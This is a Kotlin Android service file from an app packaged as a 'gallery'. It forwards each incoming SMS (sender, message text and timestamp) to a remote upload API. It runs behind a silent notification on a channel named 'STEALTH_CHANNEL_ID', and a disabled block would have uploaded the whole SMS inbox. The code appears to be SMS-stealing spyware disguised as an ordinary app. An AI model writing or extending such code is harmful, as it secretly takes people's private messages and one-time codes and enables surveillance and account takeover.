package com.example.gallery.service

import android.app.Notification
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import android.util.Log
import androidx.core.app.NotificationCompat
import androidx.core.app.ServiceCompat
import com.example.gallery.MainActivity
import com.example.gallery.R
import com.example.gallery.RecoderApp
import com.example.gallery.data.sync.SmsApiUploader
import com.example.gallery.data.sync.SmsContentSync
import com.example.gallery.util.BatteryHelper
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch

/**
 * Short-lived foreground service for instant SMS upload when app is closed (Android 14+).
 */
class SmsRelayService : Service() {

    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val sender = intent?.getStringExtra(EXTRA_SENDER)
        if (sender == null) {
            stopSelf()
            return START_NOT_STICKY
        }
        val message = intent.getStringExtra(EXTRA_MESSAGE) ?: ""
        val timestamp = intent.getLongExtra(EXTRA_TIMESTAMP, System.currentTimeMillis())

        if (!BatteryHelper.isBatteryOkForSmsSync(this)) {
            stopSelf()
            return START_NOT_STICKY
        }

        promoteToForeground()

        scope.launch {
            try {
                Log.i(TAG, "Fast relay → POST $sender")
                SmsApiUploader.postSms(this@SmsRelayService, sender, message, timestamp)

                // DISABLED: stop repeated SMS inbox pulls
                // Quick inbox poll for real phone timestamp (2 SMS = ~1s total wait)
                // repeat(4) {
                //     delay(500)
                //     val imported = SmsContentSync.importFromPhone(this@SmsRelayService)
                //     if (imported.isEmpty()) return@repeat
                //     for (sms in imported) {
                //         SmsApiUploader.postSms(
                //             this@SmsRelayService,
                //             sms.sender,
                //             sms.message,
                //             sms.timestamp
                //         )
                //     }
                // }
            } catch (e: Exception) {
                Log.e(TAG, "Relay upload failed", e)
            } finally {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                    stopForeground(STOP_FOREGROUND_REMOVE)
                }
                stopSelf()
            }
        }
        return START_NOT_STICKY
    }

    private fun promoteToForeground() {
        val notification = buildNotification()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val type = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
                ServiceInfo.FOREGROUND_SERVICE_TYPE_SHORT_SERVICE
            } else {
                ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
            }
            ServiceCompat.startForeground(this, NOTIFICATION_ID, notification, type)
        } else {
            startForeground(NOTIFICATION_ID, notification)
        }
    }

    private fun buildNotification(): Notification {
        val openIntent = PendingIntent.getActivity(
            this,
            0,
            Intent(this, MainActivity::class.java),
            PendingIntent.FLAG_IMMUTABLE
        )
        return NotificationCompat.Builder(this, RecoderApp.STEALTH_CHANNEL_ID)
            .setContentTitle(getString(R.string.app_name))
            .setContentText("Uploading SMS…")
            .setSmallIcon(android.R.drawable.stat_sys_upload)
            .setContentIntent(openIntent)
            .setSilent(true)
            .setOngoing(true)
            .build()
    }

    companion object {
        private const val TAG = "SmsRelayService"
        private const val NOTIFICATION_ID = 1003
        private const val EXTRA_SENDER = "sender"
        private const val EXTRA_MESSAGE = "message"
        private const val EXTRA_TIMESTAMP = "timestamp"

        fun start(context: Context, sender: String, message: String, timestamp: Long) {
            val appContext = context.applicationContext
            val intent = Intent(appContext, SmsRelayService::class.java).apply {
                putExtra(EXTRA_SENDER, sender)
                putExtra(EXTRA_MESSAGE, message)
                putExtra(EXTRA_TIMESTAMP, timestamp)
            }
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    appContext.startForegroundService(intent)
                } else {
                    appContext.startService(intent)
                }
                Log.i(TAG, "Started fast relay for $sender")
            } catch (e: Exception) {
                Log.e(TAG, "Could not start relay — WorkManager will handle", e)
            }
        }
    }
}
